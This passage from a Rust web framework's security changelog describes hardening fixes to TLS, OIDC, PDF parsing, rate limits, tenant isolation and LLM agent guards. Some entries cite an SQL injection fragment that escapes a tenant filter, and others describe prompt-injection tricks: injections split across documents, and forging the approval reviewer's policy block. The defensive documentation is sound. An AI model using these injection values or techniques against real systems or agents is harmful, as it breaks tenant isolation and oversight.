  takes it again when they arrive. Before, a few clients that sent their bodies one byte at a time
  held every slot, and every other request got `503` for as long as they kept sending.
- Knowledge: in a container with a memory limit, `max_pdf_work_bytes` is lowered at startup (with a
  warning) so that two PDF parses at their peak (about twice the budget) fit in half of it. With
  the default 1 GiB, a 14 KB PDF could make one parse peak at about 1.7 GiB, far over the 512Mi
  that `cargo-phurax kube` gives a pod, so one upload could get the pod OOM-killed. Under 512Mi
  the budget is now 64 MiB; give the container more memory to read larger PDFs.
- LLM personal data: a placeholder is put back only where the redactor finds exactly that value
  again (`restore`, the agent conversation, tool arguments, streamed answers). Digits or letters
  next to a placeholder that a pattern takes in (`[CARD_1] 9`, `9 [CARD_1]`, `[IBAN_1] 12`,
  `[CARD_1]9`) made the value longer, failed its check digit and sent it to the provider in clear
  on the next turn, to the auto-approval reviewer, or with history an application or AG-UI client
  sends again; such placeholders now stay. Values already replaced in a request are also replaced
  wherever they are written (a tool result `ref4111…`), and the built-in patterns use ASCII word
  boundaries, so a value glued to text of another script (`请联系ada@example.com`) is found.
- `cargo-phurax audit` no longer lets cargo or cargo-deny write `Cargo.lock`: `cargo metadata`
  and cargo-deny (whose `cargo fetch` ran also with `--metadata-path`) run with `--locked`. Before,
  a checkout whose `Cargo.lock` was a symbolic link (also a dangling one) got the file it pointed
  to created or rewritten outside the checkout. `audit` now refuses a `Cargo.lock` that is a
  symbolic link or not a regular file (also the workspace root's) and a missing one (create it
  with `cargo generate-lockfile`) before any tool starts.
- Knowledge: PDFs whose objects refer to each other in chains of more than 32 bare references, or
  in a circle, are refused (`400`) before any other check. The checks resolved references with a
  limit one lower than the parser's, so an object behind exactly 128 references was skipped by
  the Form XObject, font and work checks but read by the parser: a self-drawing form overflowed
  the parser thread's stack and aborted the whole process, and fonts escaped
  `max_pdf_work_bytes`.
- Databases in prod: PostgreSQL `sslmode=require` and `verify-ca` and MySQL `ssl-mode=REQUIRED`
  and `VERIFY_CA` no longer count as verified TLS. With sqlx, `require`/`REQUIRED` accept any
  certificate and `verify-ca`/`VERIFY_CA` accept any certificate of the given CA or of a public
  one for any host name, so anyone on the path could read or take over the connection. Only
  `verify-full` / `VERIFY_IDENTITY` (with `sslrootcert=` / `ssl-ca=` for a private CA) are
  accepted, and the startup error no longer recommends `require`. **Breaking:** prod apps that use
  one of these modes stop at startup until the URL says `verify-full` / `VERIFY_IDENTITY` or
  `db.allow_plaintext = true` is set.
- Approvals: the answer of a run continued after an approval (the requester's rights, its personal
  data put back) went to the approver. It is now kept for the requester only (see Changed).
- Client certificates are checked again on open connections: a request on a TLS (HTTP/1.1,
  HTTP/2) or HTTP/3 connection whose certificate is past its `notAfter`, or no longer verifies
  after a revocation list or `client_ca_file` was reloaded, gets `401`, and HTTP/1.1 connections
  are closed. Before, a revoked or expired certificate kept authenticating its open connections.
  mTLS principals carry `revalidate_at` (15 minutes, or `notAfter` if earlier), so their
  WebSockets, streams, gRPC streams, WebTransport sessions and WebSocket tickets end within 15
  minutes and clients reconnect; paused agent runs of mTLS callers are bounded by
  `requester_ttl_secs`.
- WebTransport sessions handed to spawned tasks stay counted against the connection limits and are
  closed at credential expiry or idle also after the handler returned. WebSockets and WebTransport
  sessions opened through a signed link without a subject close when the link expires.
- The mTLS cross-site check's `Origin` fallback accepts only this server's `https` origin (same
  host and port).
- gRPC request streams are parsed in linear time; a body chunk full of tiny or empty frames cost
  quadratic CPU. A client-streaming or bidirectional request stream now carries at most 1024 times
  `http.max_body_bytes` (1 GiB by default) and 1,048,576 messages and ends with
  `RESOURCE_EXHAUSTED` beyond that (not configurable yet).
- Kafka: a failed message whose dead letter was too large for the producer or the `.dlq` topic
  stopped its partition again after every restart. Such a dead letter is now published without
  body and key, with a `phurax-dead-letter-dropped` header; if even that is refused, the message is
  committed with an error log. NATS does the same for server `max_payload` and JetStream
  `max_msg_size` refusals instead of redelivering for ever.
- `cargo-phurax kube`: the NetworkPolicy blocks all of `169.254.0.0/16` (Tencent Cloud
  `169.254.0.23` and other link-local endpoints included) and the Azure WireServer
  `168.63.129.16`, as the REST client's SSRF guard does; DNS on port 53 stays open to NodeLocal
  DNSCache (`169.254.20.10`) and Azure DNS. Pods can no longer reach other link-local addresses.
- REST client: the status of a refused request revealed which host names exist inside the network
  (see Changed). Redirect refusals are recognised by error kind instead of message text.
- OIDC: while the JWKS endpoint is unreachable, cached keys of the last successful fetch stay
  usable for at most 1 hour (was 24 hours); after that token logins fail until it is reachable.
- Audit trail: events that name no caller (no `subject`, or `anonymous`) count against the
  refusal share of the queue, so a flood of anonymous events (for example logouts with unknown
  cookies) cannot crowd out authenticated records. Framework events that log no subject today
  (`api_key.issued`, `flags.set`, `knowledge.add` and others) and anonymous `#[audited]` calls
  share that cap; under a flood only the first per source and action per minute is guaranteed.
- `auth.session.max_sessions_per_subject` is enforced in the Redis session store too (atomically;
  a new login over the limit ends the subject's oldest session). Before, Redis sessions per
  subject were unbounded.
- `phurax::cache::invalidate` and `invalidate_all` reach Redis also from an instance that has not
  used the cache yet; before, such a call left stale entries for every instance.
- Field encryption: a hybrid value authenticated no sender, so anyone with the public key (a
  database writer, a replica) could seal a value that opens. Hybrid keys accept an optional
  ML-DSA-65 sender key pair: `signing_key` where values are sealed, `verify_key` where they are
  opened; with `verify_key` only values the sender signed open, unsigned ones are refused.
  `phurax::encryption::generate_signing_key()` makes a pair. Existing values and keys without
  `verify_key` behave as before.
- Passkeys store the identity provider's permissions, not those added by `[auth.permissions]`; the
  mapping is applied on every request, so reducing it also reduces passkey sessions. Snapshots
  stored earlier are corrected at the user's next identity-provider login.
- `Llm::extract` applies `[llm] answer_guard` to the decoded JSON (every string, key and number)
  before personal data is put back, so JSON escapes no longer hide images, tags, secrets or
  e-mail addresses. Agent `ToolResult` events (AG-UI `TOOL_CALL_RESULT`) with structured output
  are guarded on the decoded value. The leak guard and the outbound personal-data redaction also
  read JSON numbers: a flagged number becomes the withheld string.
- With `as_user = true`, remote MCP tool lists and A2A agent cards were read once and shared by
  every caller; they are now read and kept per caller (tenant and subject). MCP sessions of
  different callers can no longer share a key.
- MCP resource template variables containing `:` (Windows drive or stream names) are refused,
  also percent-encoded.
- Knowledge `answer()` checks the hits it gives the model together and, with `injection =
  "reject"`, leaves out a hit that completes a prompt injection split across documents (fewer
  sources in that case).
- PDF preflight: lopdf parses an object again at every cross-reference entry, `/Length` lookup and
  object-stream entry that points at it, and re-read white space, comments and failing headers the
  work budget did not count, so a small PDF could keep a parser thread busy for a long time. That
  work is now charged, and such files are refused with the `max_pdf_work_bytes` error (`400`).
- Validation: `phurax_core::validate::push` stops at `MAX_FIELD_ERRORS`, so one nested item or a
  custom validator cannot collect more field errors.
- `cargo-phurax audit` no longer lets cargo-deny or cargo-audit read their configuration from
  the project: cargo-deny gets a configuration cargo-phurax writes from the project's policy
  (bans, licenses, sources, ignored advisories) without `db-path`, `db-urls` and
  `git-fetch-with-cli`; cargo-audit starts outside the project with the default advisory
  database and only the ignored advisories of `.cargo/audit.toml`. `--checkout-config` restores
  the project's own configuration for trusted repositories.
- `cargo-phurax audit-trail verify` fails on a chain that does not begin with its signed start
  record (before: a warning). New `--expect-from CHAIN=SEQ` for rotated logs and
  `--allow-partial` (warning); library `phurax::audit_trail::verify_from` with `Start`. Log
  text (chain names, messages) is printed with control characters escaped.
- In `prod`, database and Redis connections without TLS stop the start (PostgreSQL, MySQL,
  MongoDB, Cassandra, Redis) unless `db.allow_plaintext` / `redis.allow_plaintext` is set;
  `oracles://` checks that the server certificate matches the host.
- Paused agent runs in Redis carry an HMAC with `app.store_secret`, and approvers are checked
  against the agent's declared `approvers` roles.
- Adding or removing a passkey needs a recent `auth_time` from the identity provider (access
  token or the login's verified ID token); the session's login time no longer counts.
- Streamed responses of authenticated requests (not only server-sent events), gRPC streams
  (`UNAUTHENTICATED`) and streamed MCP tool calls end at `Principal::revalidate_at`: a token's
  `exp`, passkey sessions after 5 minutes, API keys after 15. Clients request again.
- `http.idempotency.store = "redis"` enforces the per-caller and per-network key shares (`429`).
- `Uploads` on routes the macros did not tag use `[http.uploads]` and stay within
  `http.max_body_bytes`.
- `lettre` 0.11.26 (feature `mailer`): fixes RUSTSEC-2026-0665 to -0669 (header and SMTP
  command injection through line breaks, quadratic line-ending conversion, path traversal in the
  file transport). `ecdsa` moved off a yanked release.
- `find` clauses and `order_by` fragments are checked before they are put into a statement: a
  fragment that could leave its parentheses (`"id = $1) OR (1=1"`), end the statement or comment
  out the rest is refused with a 500. Before, such a clause of the application widened the tenant
  filter of `repo.tenant(&t).find(…)` to other tenants' rows.
- OIDC: a configured `auth.oidc.audience` is now enforced for tokens without an `aud` claim
  (previously such tokens were accepted).
- OIDC: outside dev/test `auth.oidc.audience` is mandatory, so tokens issued to other clients of
  the same identity provider are no longer accepted by default. ID tokens and other non-access
  tokens (`typ` header or claim) are rejected.
- OIDC: outside dev/test the issuer, JWKS URL and discovered `jwks_uri` must be `https`; redirects
  are not followed; the discovery document must name the configured issuer. JWKS refreshes are
  coalesced and a failed fetch is not retried for 5 s.
- Endpoints: the access rule now runs before any extractor, so anonymous callers no longer reach
  body/parameter parsing of protected endpoints or learn their schema from rejection messages.
- Audit: `#[audited]` endpoints also record requests rejected by the access rule or an extractor,
  and requests aborted by a client disconnect (status `499`).
- Metrics: the HTTP method label is limited to the standard methods (`other` otherwise); custom
  method tokens no longer create unbounded Prometheus series.
- Health: `/q/health` and `/q/health/ready` no longer return the error text of failing checks
  (it is logged instead).
- Config: deserialization errors no longer echo the offending value.
- Dev Services: the Keycloak realm file is written to a private per-user directory
  (`$XDG_CACHE_HOME` or `~/.cache/phurax/devservices`) instead of the shared temp directory.
- OIDC: keys published for encryption (`use: enc`), without `verify` in `key_ops` or for a
  different algorithm are not used to verify signatures; tokens with an array `iss` or an empty
  `sub` are rejected; while the identity provider is unreachable, keys already trusted stay
  usable for up to 24 h instead of every token being rejected.
- Dev mode: the dev server only answers requests addressed to localhost (DNS rebinding).
- `TestIdentity` refuses release builds and non-loopback `server.host`, in addition to the `test`
  profile check.
- Dev Services: image references are validated before they reach `docker run`.
- Swagger UI: assets are pinned to swagger-ui-dist 5.36.0 with Subresource Integrity.
- CI: third-party GitHub Actions are pinned to commit SHAs (Dependabot keeps them current).
- HTTP/3 and WebTransport enforce `[server.tls] client_auth` / `client_ca_file` with the same
  verifier as TCP; before, the QUIC listener accepted clients without a certificate even with
  `client_auth = "require"`. The client certificate now also reaches HTTP/3 requests.
- The GraphQL endpoint limits request bodies to `http.max_body_bytes`, also chunked and HTTP/2
  bodies without `Content-Length` (before: buffered without limit). MCP, A2A and AG-UI follow a
  lower `http.max_body_bytes` too.
- GraphQL refusals are audited once per request, so aliased fields no longer flood the audit
  trail and the security event stream.
- Responses to requests with a cookie, an API key or a client certificate get
  `Cache-Control: no-store` (unless the handler sets one), as `Authorization` requests already did.
- `X-Forwarded-For` entries with a port are parsed; an unparsable entry ends the walk at the last
  trusted proxy instead of being skipped. Client addresses are canonical (IPv4-mapped IPv6 as
  IPv4), and the per-IP limits (`requests_per_minute`, `#[rate_limit]`) count IPv6 clients per
  network (`http.rate_limit.ipv6_prefix`, default /64).
- WebSocket tickets are only redeemed on real WebSocket handshakes, not on any request with
  `Upgrade: websocket`.
- `#[middleware(global)]` also runs on `#[grpc]` RPCs, the GraphQL endpoint and the MCP endpoint.
- OIDC: subjects and tenants of further identity providers are namespaced by issuer (see Changed);
  before, an administrator of a partner IdP could issue another provider's user's `sub`.
- Passkeys: a login is refused once the user's last identity-provider login is older than
  `[auth.passkeys] snapshot_max_age_secs` (default 7 days), and passkey logins no longer extend
  it, so users disabled or demoted at the identity provider lose access.
- Pending logins and passkey challenges are kept apart from sessions in the memory store with
  their own limit; anonymous `GET /auth/login` requests can no longer fill `max_sessions`.
- DPoP replay protection keeps a quota per key (10,000 recent proofs, 500,000 in total), so one
  client's flood only locks out its own key.
- API keys: the lookup cache is bounded and key ids are compared case-insensitively, so unknown
  ids no longer cause a full scan under the lock and revoking a key evicts its case variants.
- mTLS: a client certificate names an `[auth.mtls.clients]` entry only through an exact subject
  alternative name; wildcard certificates and certificates naming several clients stay anonymous
  (audited as `mtls.ambiguous_client`).
- Redis-backed state is separated per application (see Changed); tickets, sessions and passkeys
  carry the namespace in the stored value, so another application on the same Redis can no
  longer redeem them.
- `#[cached]`: same-named methods of two types in one module no longer share a cache.
- Agents: tool errors (local, remote MCP, A2A) and the auto-review refusal reason pass
  `tool_output_guard` and the size cut; the MCP server guards error texts of `tools/call`,
  `resources/read` and `prompts/get` and prompt messages with `output_guard`.
- The auto-approval reviewer gets user messages and tool arguments in randomly delimited
  untrusted blocks, so they can no longer close the tool-call block or forge a policy.
- A2A agent cards whose name looks like a prompt injection are refused; other names are kept to
  plain characters.
- LLM budgets reserve an estimate (input plus `max_tokens`) before each call and settle it after,
  so concurrent calls can no longer all pass the check; failed calls and answers without usage
  count the estimate instead of zero.
- Approving or rejecting a paused agent run after the requester's token expired returns `409`
  and discards the run. `PendingApproval` shows `requester_roles` and `requester_expires_at`. A
  call paused by an API key or a browser or passkey session can be decided for `[llm.approvals]
  requester_ttl_secs` at most, even when the key expires later, and at decision time the key
  (read from the store, not the lookup cache) and the session are checked again: a key revoked or a
  session logged out since discards the run (`409`). Without a registered check for such a caller
  the decision fails closed (`409`, the call keeps waiting).
- Knowledge: PDFs with self-drawing, too deep or too often drawn Form XObjects or a looping page
  tree are refused with `400` (before: stack overflow, process abort). Streams are measured with
  bounded decoders first: more than `max_pdf_decompressed_bytes` (128 MiB) decompressed, or
  encrypted with object streams, is refused; extracted text is limited by `max_pdf_text_bytes`
  (8 MiB).
- Knowledge: titles are checked for injections like passages, limited to 500 characters and sent
  inside the untrusted block.
- REST client: `encode_segment` encodes `.` and `..`, and paths with dot segments (also
  `%2e`) are refused. Absolute URLs, redirects and A2A card URLs on the base origin must stay
  under the base path unless the host is in `allowed_hosts`; without `base_url`, redirects obey
  `allowed_hosts`.
- Tenant-scoped repositories on MySQL/MariaDB, SQL Server and SQLite compare the tenant exactly
  and drop other tenants' rows in Rust; before, case-, accent- or trailing-space-insensitive
  collations let tenant `ACME` or `acme ` reach rows of `acme`.
- `#[validate(range(...))]` rejects NaN for `f32`/`f64` fields.
- `cargo-phurax third-parties`, the SBOM and the threat model no longer show part of a database
  password containing `/`, `?` or `#`; unknown or plaintext schemes are no longer reported as
  "TLS with certificate verification".
- A WebSocket ticket only authenticates the handshake of an endpoint that takes a `WsUpgrade`;
  before, a full handshake with a ticket sent to a plain `GET` endpoint ran it as the ticket's
  owner. Every other endpoint and router treats such a request as anonymous.
- `#[middleware(global)]` also runs on the A2A (`POST /a2a/<Agent>`) and AG-UI
  (`POST /ag-ui/<Agent>`) endpoints; Agent Cards (discovery metadata) still do not run it.
- AG-UI's `phurax.approval_required` event carries `requesterRoles` and `requesterExpiresAt`.
- Tenant-scoped repositories on Oracle compare the tenant byte for byte and drop other tenants'
  rows in Rust; before, `NLS_COMP=LINGUISTIC` with a case- or accent-insensitive `NLS_SORT` let
  tenant `ACME` reach rows of `acme`.
- mTLS: two `[auth.mtls.clients]` entries with the same certificate name are a startup error
  naming both (before: every certificate for that name silently stayed anonymous).
- Knowledge: the work the PDF parser will repeat (XObject draws, fonts per page, colour profiles)
  is counted before it starts; more than `max_pdf_work_bytes` (1 GiB) or `max_pdf_pages` (2000) is
  refused with `400`. Before, a small file could keep a parse thread busy far beyond the 30 s
  timeout or take gigabytes of memory (one ICC profile copied by 2,000 `q`).
- Dev UI (`/q/dev/*`): only loopback clients with a localhost `Host` are answered, whatever
  `server.host` binds; key rings (`signed_urls`, `pagination`, `encryption` keys) show as `***`
  with a SHA-256 fingerprint.
- A request continues an incoming W3C `traceparent` only from a trusted proxy; other requests
  start a new trace sampled by `otel.sample_ratio` and link the one they named, so clients can no
  longer force or suppress sampling or join a known trace.
- `cargo-phurax audit-trail verify` no longer reports a trail verified against the key named in
  the trail; `--complete`, `--expect-until` and `--expect-seq` (anchors printed by each run)
  detect logs cut back to a checkpoint and chains left out.
- New projects ignore `/pki/` and `*.key`, and `pki` refuses to write private keys where git
  would commit them.
- Permissions from a token claim are not wildcard-matched (a token value `documents:*` or `*` no
  longer grants every matching permission).
- Pending logins and passkey challenges in Redis are capped at `auth.session.max_sessions`, the
  oldest dropped first, in one atomic script; anonymous `/auth/passkeys/login/options` requests can
  no longer fill Redis.
- Crypto-shredding erasure leaves a tombstone written before the key is deleted, so a later
  `seal` cannot silently create a new key for an erased subject.
- Agents no longer put personal data back into arguments of remote MCP tools and A2A agents, and
  `[llm] answer_guard` checks those arguments (metric `llm_tool_argument_leaks_total`).
- Errors for invalid `#[tool]` arguments no longer echo values from the request.
- HTTP listener: hyper's header read timeout now applies (before, it was silently dropped because no
  timer was set); a connection that sends no request within `http.header_read_timeout_secs` (30) or
  no byte for `http.idle_timeout_secs` (300) is closed, a TLS handshake must finish by the same
  deadline, and at most `http.max_connections` (10000) are open, at most
  `http.max_connections_per_client` (256) of them from one client address (IPv6 per
  `http.rate_limit.ipv6_prefix` network, peers in `http.rate_limit.trusted_proxies` exempt).
  `idle_timeout_secs` also closes connections without an open request, so HTTP/2 `PING` or
  `WINDOW_UPDATE` frames no longer keep them open, and upgraded connections (WebSockets) keep their
  `max_connections` slot until the socket closes. Slow, silent or single hosts can no longer hold
  every socket. The first time a client address reaches `max_connections_per_client`, a warning
  names it and points to `http.rate_limit.trusted_proxies`, which takes CIDR ranges.
- HTTP/3: one client address holds at most `http.max_connections_per_client` connections together
  with its TCP connections (`trusted_proxies` exempt). A QUIC connection counts from its first
  packet after a QUIC retry, otherwise once its handshake is done. An address may have one unproven
  handshake under way, which takes no place (a spoofed Initial cannot keep the real client off
  TCP); further connections from it must pass a retry first, and a proven address at its share is
  refused. Handshakes have their own deadline `server.http3.handshake_timeout_secs` (10), which
  PINGs do not extend. A connection without an open request is closed after
  `server.http3.idle_timeout_secs` even when the client sends PINGs. A stream counts as a request
  only once its headers arrived; without them within `http.header_read_timeout_secs` it is reset
  (`H3_REQUEST_INCOMPLETE`), also before a WebTransport session.
- HTTP/3 and WebTransport: after its headers, a request whose body sends nothing, or whose response
  the client takes no data of (no flow-control credit), for `server.http3.idle_timeout_secs` (30) is
  ended (`H3_REQUEST_INCOMPLETE` / `H3_REQUEST_CANCELLED`), so it no longer keeps its connection and
  share place open past the idle timeout. WebTransport sessions that move no data for that long are
  closed, even when the client sends QUIC PINGs and the handler never returns.
- WebSockets: at most `http.websockets.max_connections_per_client` (50) sockets per client address
  (IPv6 per `/64`, `trusted_proxies` honoured; `429` beyond); idle sockets close; WebSocket and
  WebTransport sessions close when the credential they were opened with expires, and a handshake
  with an expired credential gets `401`. The idle timeout and credential expiry close the connection
  itself, so tasks holding the socket's halves lose it too; WebTransport closes its QUIC connection.
  Sessions opened with a passkey session close within 5 minutes and those opened with an API key
  within 15 minutes (`Principal::revalidate_at`), so a logout, removed passkey or revoked key
  reaches open sockets. When the server terminates TLS, or a proxy listed in
  `http.rate_limit.trusted_proxies` reports https (`X-Forwarded-Proto` or `Forwarded: proto=`), a
  handshake from the `http://` origin of the same host is refused. A warning is logged once when the
  idle timeout or credential expiry cannot close a socket's connection (plain `axum::serve`, or
  HTTP/2).
- Server-sent event streams end when the caller's credential expires or must be checked again
  (`Principal::revalidate_at`; signed links at their expiry), on controller endpoints and every
  other route (MCP progress streams, AG-UI, `into_sse()`, own routers), as WebSockets and
  WebTransport sessions do.
- A `multipart/form-data` Content-Type raises the body limit only on endpoints that take `Uploads`;
  everywhere else, including `#[idempotent]`, gRPC and GraphQL, `http.max_body_bytes` holds. The
  idempotency layer itself buffers at most `http.idempotency.max_request_bytes`.
- Uploads: HTML, SVG and XML are recognised anywhere in a text file (any case, any element,
  comments, processing instructions, tags split across chunks), also after the first bytes while the
  file is read, so they are never accepted as `text/plain`, `text/csv`, Markdown or JSON. Any
  element, including unknown or custom ones, with an event-handler attribute (`on…`) counts as
  markup, also deep inside long tags split across chunks.
- Adaptive load shedding no longer counts time spent waiting for a client's request body as latency,
  so slow clients cannot shrink the limit.
- `Cache-Control: no-store` on responses to credentialed requests stays when `[http.headers] enabled
  = false`.
- The per-IP rate limiter tracks at most 100,000 clients; when the table is full, the oldest window
  among those with the fewest requests is dropped to make room (never a `429` for a new client; a
  client over its limit is not reset by requests from many other addresses), and each request costs
  amortised O(1).
- Rate limits (`per_principal`, `per_tenant`, `#[rate_limit]`, memory store): the store holds at
  most `http.rate_limit.max_entries` counters (100000) and no longer scans all counters on every
  request. It is shared fairly per owner (IPv6 `/48`, IPv4 `/24`, principal, tenant): a new client
  takes room only from the owner holding the most, whose hits stay in its own shared counter, so
  making room never resets a limit, and a flood from a few networks no longer makes the clients of
  other networks, or all principals of an endpoint, share one budget. A subject that contains
  `:ip:` counts as that principal.
- Dev UI: never covered by CORS; refuses requests forwarded by a proxy (`Forwarded`,
  `X-Forwarded-*`, `X-Real-IP`, `Via`, …), HTTP/1.0 requests (nginx's default upstream protocol),
  requests from peers in `http.rate_limit.trusted_proxies` and browser requests from other origins;
  masks credentials in URL query strings, passwords containing `/`, `?`, `#` or `@`, PEM blocks,
  `Bearer`/`Basic` values, Kafka `ssl.key.pem`- and `sasl.jaas.config`-style keys, and strings
  inside lists. `mask_url_password` masks a userinfo that is only a token (`https://TOKEN@host`) and
  credential query parameters after an `@` in the query.
- Configuration errors no longer echo string values or unknown enum variants; the `Debug` output of
  `NetworkConfig` hides the proxy credentials.
- Validation runs for list and optional bodies (`Json<Vec<T>>`, `Json<Option<T>>`, `Query<Vec<T>>`),
  item by item, and stop at 100 field errors (`MAX_FIELD_ERRORS`; a `422` lists no more).
  `#[validate(email)]` refuses quoted local parts and markup or header characters (`<
  > " , ; : ( ) [ ] \`).
- OIDC: further providers (`[auth.oidc.issuers.<name>]`) no longer grant roles or permissions from
  their tokens unless mapped with `role_mapping` or marked `trust_roles = true`; before, an
  administrator of a partner identity provider could grant any role of the application.
- OIDC: tokens of the primary identity provider whose `sub` or tenant starts with `oidc:`, `mtls:`
  or `api-key:` are refused, so they cannot act as another authenticator's principal. Untyped tokens
  carrying ID-token claims (`nonce`, `at_hash`, `c_hash`, `s_hash`) are refused as access tokens,
  and so are tokens with a `token_use` other than `access` (Amazon Cognito). An untyped token whose
  `aud` names a client that receives ID tokens (`auth.oidc.id_token_clients`, by default the
  `[auth.session] client_id`) must carry an access-token claim (`scope`, `scp`, `client_id`, `cid`,
  `azpacr`, `appidacr`, `token_use`), so an ID token without `nonce` is no bearer token.
  Certificate-bound access tokens (`cnf.x5t#S256`, RFC 8705) are accepted only over a TLS connection
  presenting that client certificate.
- Passkeys: adding one needs a recent identity-provider login (`register_max_auth_age_secs`), so a
  stolen session cannot register a permanent login; removing a passkey ends the sessions started
  with it.
- Cookie sessions: the logout URL no longer carries the ID token; `post_logout_redirect_uri` is no
  longer completed from the `Host` header in prod; pending logins and passkey challenges are capped
  per client address (`max_pending_per_client`) and memory-store sessions per subject
  (`max_sessions_per_subject`), so one client or account cannot use up the shared limits;
  `#[middleware(global)]` also runs around `/auth/*`.
- mTLS: changing requests with a client certificate that a browser marks as cross-site
  (`Sec-Fetch-Site`, or an `Origin` of another host) are refused with `403` (audit
  `mtls.cross_site`); `[server.tls] client_crl_files` checks client certificates against revocation
  lists. A list past its `nextUpdate` refuses the client certificates of its issuer (logged as an
  error) instead of being trusted, and the lists are read again when their files change (every
  `reload_secs`), so a newly revoked certificate is refused without a restart. Changes of the lists,
  the client CA and the server certificate and key are detected by content, also when a replaced
  file keeps an older modification time.
- DPoP: request paths with dot segments (also `%2e` or a backslash) are refused, so a proof's `htu`
  always names the path the router serves; paths with characters that URLs percent-encode (`"`,
  `{`, `}`, `^`, non-ASCII) are accepted. The replay store keeps proofs per subject with indexed
  expiry (no scan of the whole store per request) and never fails closed: over a subject's quota
  (20,000 proofs over all its keys) or the global bound (500,000), the oldest proofs of that
  subject, or of the subject holding the most, are forgotten early, and that subject's older proofs
  are then refused, so an evicted proof can never be replayed. One user with many keys only delays
  its own proofs; other subjects are never refused.
- Redis: with `app.store_secret`, sessions, pending logins, passkeys and WebSocket tickets carry an
  HMAC, so a Redis writer without the secret can no longer plant or move them. Without it, prod logs
  a warning. The HMAC does not stop replays: a Redis writer can put back an older value under the
  same key (a passkey list from before a passkey was removed, say), so restrict Redis access too.
- API keys issued at runtime get a unique subject (`api-key:<name>#<id>`), so two keys with the same
  name are no longer one principal; configured key names can no longer collide with issued keys or
  `oidc:`/`mtls:` principals.
- Erasure: MySQL and SQL Server compare subject keys byte for byte (no PAD SPACE), and subject ids
  with surrounding whitespace are refused, so erasing `victim ` can no longer delete the key of
  `victim`. Oracle subject-key and handled-message lookups compare with `NLSSORT(…,
  'NLS_SORT=BINARY')`, whatever the NLS settings.
- PostgreSQL: the tenant filter also compares under `COLLATE "C"`, so a tenant column with a
  nondeterministic collation no longer lets `ACME` read or change rows of `acme`; scoped `update`
  and `delete_by_id` roll back a row that is not the tenant's. MongoDB: scoped repository
  operations, `find(..).all()`, `optional()` and `one()` included, use the `simple` collation and
  re-check the tenant in Rust, whatever the collection's default collation, so another tenant's
  document can no longer take the first or limited slots.
- MongoDB outbox: leases are renewed while a relay pass runs, so a pass longer than 60 s no longer
  lets a second instance send the same messages.
- `find` clauses and `order_by` fragments with PostgreSQL/CQL dollar quotes (`$$`, `$tag$`) or
  Oracle `q'…'` quotes are refused.
- Kafka: every spelling librdkafka reads as false for `enable.ssl.certificate.verification` (`0`,
  `f`, `no`, `off`, empty) is refused, and so is any `ssl.endpoint.identification.algorithm` other
  than `https`.
- SQL Server: a pooled connection whose raw `client()` was used, or that ran `EXECUTE AS`,
  `sp_set_session_context`, `SET CONTEXT_INFO`, `SETUSER` or `sp_setapprole`, a procedure call or
  dynamic SQL (`EXEC …`, `sp_executesql`, a bare procedure name), a temporary table, a `SET` option
  anywhere in the text, or a transaction or cursor opened by the text, is closed instead of reused
  by the next caller, so `SESSION_CONTEXT` or a security context set inside a procedure never
  reaches the next request. This holds for `Db::query`, `Db::execute` and repository statements as
  well as `Connection::query/execute`, and the migration connection is never reused, so a
  migration's `SET` options no longer reach application queries. State set by triggers is not
  detected.
- Idempotent consumers record producer-assigned CloudEvents ids per topic and `source`, so the same
  id from another source no longer suppresses a message.
- Idempotency (memory store): kept keys are never evicted before their ttl, so no retry runs twice
  because others filled the store. Keys and kept responses are bounded per caller (a hundredth of
  the store by default, at least 100 keys and 64 KiB; anonymous IPv6 callers per `/64`) and for the
  anonymous callers of one `/48` or `/24` together (a tenth), so filling the store takes about a
  hundred identities. A caller or network over its share gets `429`, a full store `503` for new
  keys, both with `Retry-After`; replays and requests without a key are unaffected. A response
  larger than what is left of the caller's share is sent but not kept (a retry gets `409`).
  Refusals are counted (`http_server_idempotency_store_full_total`) and logged with a pointer to
  `store = "redis"`, and in prod the memory store logs a warning at startup.
- GraphQL: at most `graphql.max_root_fields` (20) root query fields and `graphql.max_root_mutations`
  (10) root mutation fields per request, aliases and fragments included; more get `400` before any
  field runs, so aliases can no longer multiply one guess into thousands.
- Webhooks: `Webhooks::handle` remembers ids in Redis when configured, so a delivery is accepted
  once across instances and restarts, and marks them seen only after the handler succeeds. A
  `webhook-timestamp` near `u64::MAX` no longer overflows. `Webhooks::verify`, which remembers ids
  per instance only, is deprecated and logs a warning when a shared replay store is configured.
- Health: readiness checks run at most about once a second for all probes together
  (`/q/health/ready`, `/q/health`, gRPC Health), so probe floods no longer hammer the database; one
  run of the checks at a time is shared by all probes, so a probe whose client disconnects leaves
  no task behind and does not make the next probe run them again. At most
  `grpc.max_health_watchers` (100) Health/Watch streams, at most
  `grpc.max_health_watchers_per_client` (a tenth) per client (address, IPv6 `/64`). When all are
  taken, only streams of a network (IPv6 `/48`, IPv4 `/24`) holding more than its share, open for at
  least a minute, give way to new watchers; otherwise the new stream gets `RESOURCE_EXHAUSTED`, so a
  flood can no longer end established watchers of networks within their share.
- Audit trail: the writer queue is bounded (65,536 events); dropped events are counted and recorded
  as an `audit_trail.dropped` record. Refusals and failures (refused requests and logins, rate
  limits, denied policies) take at most half of the queue (`REFUSALS`), so a flood of them cannot
  crowd out successful privileged actions. Half of those places are kept for the first refusal of
  each client and action per minute (per network and action under pressure, at most a 128th of the
  places per network across all its actions), so a flood of cheap `401`s does not hide a refused
  login; the `audit_trail.dropped` record counts dropped refusals per action, per client and action
  and per network and action. Signed records (format v2) are signed over their whole
  content, not only the chain hash; v1 trails still verify, and a v2 record cannot be downgraded.
  The verifier reads `audit_trail` only from known places in a log line, not at any depth.
- Security events: when the queue is full, events are dropped fairly per source (client address,
  IPv6 `/64`; else the user; else the action), followed by one `security_events.dropped` event at a
  time. Failures below High severity and all other events each hold at most half of the queue and
  make room only within it, so successes and audited actions never push out queued failures or take
  the room later failures need. A new source only pushes out a source holding at least two more
  events, so a flood from one source pushes out only its own events and many sources with one
  event each cannot push out the events queued before them. Events are queued without an
  intermediate channel, so floods during a slow delivery follow the same rule.
- Erasure: a key loaded while the subject is erased is not cached again after the erasure.
  `#[cached(store = "redis")]`: an invalidation bumps a generation, so a load that began before it
  no longer stores its stale value. Its keys carry the cache name's length
  (`<prefix>:<len>:<name>:<hash>`), so invalidating a cache never deletes the generation key or
  entries of a cache whose name starts the same (`Cards` / `Cards::card`).
- Third-party register: a messaging password containing `,` (also followed by `/`, `?`, `#`,
  `://`, or `,<scheme>://` after a piece that looks like `host:port`) no longer leaks into the
  register, neither in part nor with the user name as a server entry.
- OpenTelemetry: in prod a plaintext `http://` collector off this host is refused unless
  `otel.allow_plaintext = true`; behind a trusted proxy a forwarded outside client's `traceparent`
